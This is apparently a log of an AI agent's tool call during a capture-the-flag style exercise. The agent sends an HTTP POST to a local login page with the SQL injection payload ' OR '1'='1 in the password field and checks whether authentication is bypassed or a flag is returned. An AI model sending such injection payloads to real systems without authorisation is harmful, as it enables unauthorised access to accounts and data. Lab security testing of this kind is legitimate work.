# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送密码字段第一个SQL注入Payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for flag or auth bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"POST","post-params":"username=admin\u0026password=' OR '1'='1","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32827/index.php"},"human_readable_thought":"发送密码字段第一个SQL注入Payload","identifier":"sqli_password_payload1","next_movements":[{"id":"test_auth_bypass","op":"doing"}]}
```

